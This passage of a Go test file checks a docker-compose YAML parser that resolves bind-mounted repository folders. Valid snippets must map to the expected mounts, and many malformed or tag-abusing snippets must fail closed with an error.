		"services:\n  app:\n    volumes:\n      - type: bind\n        source: ./docs\n        target: /docs\n        bind: {propagation: \"private\"extra}\n",
		"services:\n  app:\n    volumes:\n      - type: bind\n        source: ./docs\n        target: /docs\n        bind:\n          {,}\n",
		"services:\n  app:\n    volumes:\n      - {type: bind, source: ./docs, target: /docs, x-note: [}}\n",
		"services:\n  app:\n    volumes: [,./docs:/docs]\n",
		"services:\n  app:\n    volumes:\n      - {type: bind,, source: ./docs, target: /docs}\n",
		"services:\n  app:\n    volumes:\n      - {type: bind, source: ./docs, target: /docs, x-note: !!str \"a,b\"extra}\n",
		"services:\n  app:\n    volumes:\n      - {type: bind, source: ./docs, target: /docs, x-note: [a]extra}\n",
	} {
		if _, err := ParseComposeServiceMounts("docker-compose.yml", []byte(doc), "app"); err == nil {
			t.Errorf("malformed flow/tag compose YAML %q must fail closed with error", doc)
		}
	}
	validTaggedSeq := []byte("services:\n  app:\n    volumes: !<tag:yaml.org,2002:seq> [./docs:/docs]\n")
	if mSeq, err := ParseComposeServiceMounts("docker-compose.yml", validTaggedSeq, "app"); err != nil || len(mSeq) != 1 || !mSeq[0].IsRepo || mSeq[0].RepoSource != "docs" || mSeq[0].Target != "/docs" {
		t.Fatalf("valid separated verbatim tag before flow seq must resolve ./docs -> /docs, got mounts=%+v err=%v", mSeq, err)
	}

	// 17. Multiline wrapped bind flow options and escaped-newline quoted continuations must resolve,
	// while invalid/undeclared shorthand tags, unterminated flow/quoted options at EOF, invalid escapes
	// inside flow quotes, trailing outer commas, and standalone bad quotes must fail closed.
	for _, tc := range []struct {
		label string
		doc   string
	}{
		{"wrapped-bind-flow", "services:\n  app:\n    image: busybox\n    volumes:\n      - type: bind\n        source: ./docs\n        target: /docs\n        bind: {create_host_path: false,\n          propagation: rprivate}\n"},
		{"nested-quoted-cont", "services:\n  app:\n    image: busybox\n    volumes:\n      - type: bind\n        source: ./docs\n        target: /docs\n        bind:\n          propagation: \"rpri\\\n            vate\"\n"},
		{"declared-tag-handle", "%TAG !cfg! tag:example.com,2000:\n---\nservices:\n  app:\n    volumes: !cfg!seq [./docs:/docs]\n"},
	} {
		m, err := ParseComposeServiceMounts("docker-compose.yml", []byte(tc.doc), "app")
		if err != nil || len(m) != 1 || !m[0].IsRepo || m[0].RepoSource != "docs" || m[0].Target != "/docs" {
			t.Fatalf("%s: expected ./docs -> /docs, got mounts=%+v err=%v", tc.label, m, err)
		}
	}
	for _, doc := range []string{
		"services:\n  app:\n    volumes: !! [./docs:/docs]\n",
		"services:\n  app:\n    volumes: !bad|tag [./docs:/docs]\n",
		"services:\n  app:\n    volumes: !cfg!seq [./docs:/docs]\n",
		"services:\n  app:\n    volumes:\n      - type: bind\n        source: ./docs\n        target: /docs\n        bind:\n          {create_host_path: false\n",
		"services:\n  app:\n    volumes:\n      - type: bind\n        source: ./docs\n        target: /docs\n        bind: {propagation: \"priv\\qate\"}\n",
		"services:\n  app:\n    volumes:\n      - type: bind\n        source: ./docs\n        target: /docs\n        bind: {propagation: \"private\n",
		"services:\n  app:\n    volumes:\n      - type: bind\n        source: ./docs\n        target: /docs\n        bind: {create_host_path: false},\n",
		"services:\n  app:\n    volumes:\n      - type: bind\n        source: ./docs\n        target: /docs\n        bind:\n          \"private\"extra\n",
	} {
		if _, err := ParseComposeServiceMounts("docker-compose.yml", []byte(doc), "app"); err == nil {
			t.Errorf("malformed tag/option compose YAML %q must fail closed with error", doc)
		}
	}

	// 18. Wrapped bind maps with column-0 comments or field-aligned closing braces and closed
	// multiline environment flows must resolve, while unterminated environment flow quotes,
	// invalid %TAG scoping, and duplicate/unseparated node properties must fail closed.
	for _, tc := range []struct {
		label string
		doc   string
	}{
		{"flow-col0-comment", "services:\n  app:\n    image: busybox\n    volumes:\n      - type: bind\n        source: ./docs\n        target: /docs\n        bind: {create_host_path: false,\n# optional propagation\n          propagation: rprivate}\n"},
		{"flow-aligned-brace", "services:\n  app:\n    image: busybox\n    volumes:\n      - type: bind\n        source: ./docs\n        target: /docs\n        bind: {\n          propagation: rprivate\n        }\n"},
		{"env-flow-closed", "services:\n  app:\n    image: busybox\n    volumes: [./docs:/docs]\n    environment: [\n      A=1, \"B=two\n      words\"]\n"},
		{"anchor-and-tag", "services:\n  app:\n    volumes: &one !!seq [./docs:/docs]\n"},
	} {
		m, err := ParseComposeServiceMounts("docker-compose.yml", []byte(tc.doc), "app")
		if err != nil || len(m) != 1 || !m[0].IsRepo || m[0].RepoSource != "docs" || m[0].Target != "/docs" {
			t.Fatalf("%s: expected ./docs -> /docs, got mounts=%+v err=%v", tc.label, m, err)
		}
	}
	for _, doc := range []string{
		"services:\n  app:\n    image: busybox\n    volumes: [./docs:/docs]\n    environment: [\n      A=1, \"B=two\n      words",
		"services:\n  app:\n    image: busybox\n    volumes: [./docs:/docs]\n    environment: [\n      A=1, \"B=two\n      words\n---\n",
		"services:\n  app:\n    image: busybox\n    volumes: [./docs:/docs]\n    environment: [\n      A=1, \"B=two\n      words\n...\n",
		"%TAG !cfg! tag:example.com,2000:\n%TAG !cfg! tag:example.com,2000:\n---\nservices:\n  app:\n    volumes: !cfg!seq [./docs:/docs]\n",
		"%TAG !cfg! tag:example.com,2000:\nservices:\n  app:\n    volumes: !cfg!seq [./docs:/docs]\n",
		"%TAG !cfg! tag:example.com,2000:\n---\n---\nservices:\n  app:\n    volumes: !cfg!seq [./docs:/docs]\n",
		"services:\n  app:\n    volumes: !!seq !!seq [./docs:/docs]\n",
		"services:\n  app:\n    volumes: &one &two [./docs:/docs]\n",
		"services:\n  app:\n    volumes: &one[./docs:/docs]\n",
		"services:\n  app:\n    volumes:\n      - type: bind\n        source: ./docs\n        target: /docs\n        bind: {propagation: !ok !ok rprivate}\n",
	} {
		if _, err := ParseComposeServiceMounts("docker-compose.yml", []byte(doc), "app"); err == nil {
			t.Errorf("invalid directive/property/flow compose YAML %q must fail closed with error", doc)
		}
	}

	// 19. Wrapped plain scalars starting with apostrophe on continuation line, bind-aligned/outdented
	// flow continuations, and cross-line anchor+tag splits must resolve, while late %TAG directives,
	// empty first documents before '---', cross-line duplicate tags/anchors, and malformed non-volume
	// flows must fail closed.
	for _, tc := range []struct {
		label string
		doc   string
	}{
		{"plain-scalar-wrapped", "services:\n  app:\n    image: busybox\n    environment: [MESSAGE=it is\n      'tis the season]\n    volumes: [./docs:/docs]\n"},
		{"wrapped-bind-aligned", "services:\n  app:\n    image: busybox\n    volumes:\n      - type: bind\n        source: ./docs\n        target: /docs\n        bind: {\n        propagation: rprivate}\n"},
		{"wrapped-bind-outdent", "services:\n  app:\n    image: busybox\n    volumes:\n      - type: bind\n        source: ./docs\n        target: /docs\n        bind: {\n          propagation: rprivate\n      }\n"},
		{"separate-anchor-tag", "services:\n  app:\n    image: busybox\n    volumes: &one\n      !!seq [./docs:/docs]\n"},
	} {
		m, err := ParseComposeServiceMounts("docker-compose.yml", []byte(tc.doc), "app")
		if err != nil || len(m) != 1 || !m[0].IsRepo || m[0].RepoSource != "docs" || m[0].Target != "/docs" {
			t.Fatalf("%s: expected ./docs -> /docs, got mounts=%+v err=%v", tc.label, m, err)
		}
	}
	for _, doc := range []string{
		"---\nservices:\n  app:\n    image: busybox\n    volumes: [./docs:/docs]\n%TAG !cfg! tag:example.com,2000:\n",
		"%TAG !cfg! tag:example.com,2000:\n---\n---\nservices:\n  app:\n    image: busybox\n    volumes: [./docs:/docs]\n",
		"services:\n  app:\n    image: busybox\n    volumes: !!seq\n      !!seq [./docs:/docs]\n",
		"services:\n  app:\n    image: busybox\n    volumes: &one\n      &two [./docs:/docs]\n",
		"services:\n  app:\n    image: busybox\n    volumes: [./docs:/docs]\n    environment: [!!str !!str A=1]\n",
		"services:\n  app:\n    image: busybox\n    volumes: [./docs:/docs]\n    environment: [A=1}\n      ]\n",
	} {
		if _, err := ParseComposeServiceMounts("docker-compose.yml", []byte(doc), "app"); err == nil {
			t.Errorf("invalid late directive, empty doc, cross-line duplicate prop, or bad env flow %q must fail closed with error", doc)
		}
	}
}

func TestComposeYAMLNodeBoundaries(t *testing.T) {
	const app = "services:\n  app:\n    image: busybox\n"
	const volumes = "    volumes:\n      - ./docs:/docs\n"
	const bind = "    volumes:\n      - type: bind\n        source: ./docs\n        target: /docs\n        bind: "
	for _, tc := range []struct {
		name    string
		doc     string
		wantErr bool
	}{
		{"standalone mapping", app + "    ulimits:\n      {nofile: {soft: 1024, hard: 2048}}\n" + volumes, false},
		{"block scalar continuation", app + "    environment:\n      MESSAGE: release notes mention\n        [beta] build\n" + volumes, false},
		{"wrapped environment after volumes", app + volumes + "    environment: [MESSAGE=it is\n      'tis the season]\n", false},
		{"repeated tag after volumes", app + volumes + "    environment: [!!str !!str A=1]\n", true},
		{"outdented closing delimiter", app + bind + "{propagation: rprivate\n}\n", false},
		{"empty first document", "---\n...\n---\n" + app + volumes, true},
		{"duplicate option tag", app + bind + "!!map\n          !!map {propagation: rprivate}\n", true},
		{"duplicate environment tag", app + volumes + "    environment: !!seq\n      !!seq [A=1]\n", true},
		{"split tag and anchor", app + volumes + "    environment: !!seq\n      &settings [A=1]\n", false},
		{"adjacent collection", app + volumes + "    environment: [A=1{}]\n", true},
		{"quoted brackets", app + volumes + "    environment: ['A=1{}']\n", false},
		{"comment before flow separator", app + volumes + "    environment: [A=one\n# note\n, B=two]\n", false},
		{"missing separator after comment", app + volumes + "    environment: [A=one\n# note\n B=two]\n", true},
		{"multiline implicit key", app + volumes + "    environment: {\"A\n B\": value}\n", true},
		{"invalid escaped tag octet", app + volumes + "    environment: !<%FF> [A=1]\n", true},
		{"invalid Unicode escape", app + volumes + "    environment: [\"A=\\uD83D\\uDE00\"]\n", true},
		{"reserved key", app + volumes + "    environment:\n      @label: value\n", true},
		{"tab before compact mapping", app + "    volumes:\n      -\ttype: bind\n        source: ./docs\n        target: /docs\n", true},
		{"explicit key inside extension", app + volumes + "    x-labels: [{? name: value}]\n", true},
		{"merge inside volume item", app + "    volumes:\n      - {type: bind, source: ./docs, target: /docs, <<: {read_only: true}}\n", true},
		{"benign sibling extends and logging alias", "x-log: &log\n  driver: json-file\nservices:\n  db:\n    image: postgres\n    extends:\n      service: base\n    logging: *log\n  app:\n    image: busybox\n    logging: *log\n    environment: *log\n" + volumes, false},
		{"yaml 1.2 directive", "%YAML 1.2\n---\n" + app + volumes, false},
		{"duplicate YAML directive", "%YAML 1.1\n%YAML 1.1\n---\n" + app + volumes, true},
		{"excess volume fields", app + "    volumes: [./docs:/docs:ro:extra]\n", true},
		{"reset inherited volumes", app + volumes + "---\n" + app + "    volumes: !reset []\n", true},
		{"override inherited volumes", app + "    volumes: !override [./docs:/docs]\n", true},
		{"declared reset tag", "%TAG !ops! !\n---\n" + app + "    volumes: !ops!reset []\n", true},
		{"ordinary tag with similar name", app + "    volumes: !resettable [./docs:/docs]\n", false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			got, err := ParseComposeServiceMounts("compose.yml", []byte(tc.doc), "app")
			if tc.wantErr {
				if err == nil || len(got) != 0 {
					t.Fatalf("expected error without partial mounts, got %+v, %v", got, err)
				}
				return
			}
			want := DevcontainerComposeMount{RepoSource: "docs", Target: "/docs", IsRepo: true}
			if err != nil || len(got) != 1 || got[0] != want {
				t.Fatalf("expected %+v, got %+v, %v", want, got, err)
			}
		})
	}
}

func TestComposeMountLocations(t *testing.T) {
	const doc = "services:\n  app:\n    volumes:\n"
	for _, tc := range []struct {
		name  string
		entry string
		want  DevcontainerComposeMount
	}{
		{"drive letter", "      - C:/external:/docs:ro", DevcontainerComposeMount{Target: "/docs", Unmappable: true}},
		{"network share", "      - type: bind\n        source: \\\\host\\share\n        target: /docs", DevcontainerComposeMount{Target: "/docs", Unmappable: true}},
		{"image subpath", "      - {type: image, source: alpine, target: /docs, image: {subpath: /src}}", DevcontainerComposeMount{Target: "/docs"}},
		{"quoted line separator", "      - \"./docs:/part\u2028two\"", DevcontainerComposeMount{Target: "/part\u2028two", RepoSource: "dev/docs", IsRepo: true}},
		{"quoted folded line", "      - './docs:/part\n        two'", DevcontainerComposeMount{Target: "/part two", RepoSource: "dev/docs", IsRepo: true}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			got, err := ParseComposeServiceMounts("dev/compose.yml", []byte(doc+tc.entry+"\n"), "app")
			if err != nil || len(got) != 1 || got[0] != tc.want {
				t.Fatalf("expected %+v, got %+v, %v", tc.want, got, err)
			}
		})
	}
}

func TestComposeVolumeTargetOverride(t *testing.T) {
	const first = "services:\n  app:\n    volumes: [./first:/docs, ./media:/media]\n"
	const second = "services:\n  app:\n    volumes: [./second:/docs]\n"
	got, err := ParseComposeServiceMounts("compose.yml", []byte(first+"---\n"+second), "app")
	if err != nil || len(got) != 2 || got[0] != (DevcontainerComposeMount{Target: "/docs", RepoSource: "second", IsRepo: true}) ||
		got[1] != (DevcontainerComposeMount{Target: "/media", RepoSource: "media", IsRepo: true}) {
		t.Fatalf("expected replacement of /docs in place, got %+v, %v", got, err)
	}
}
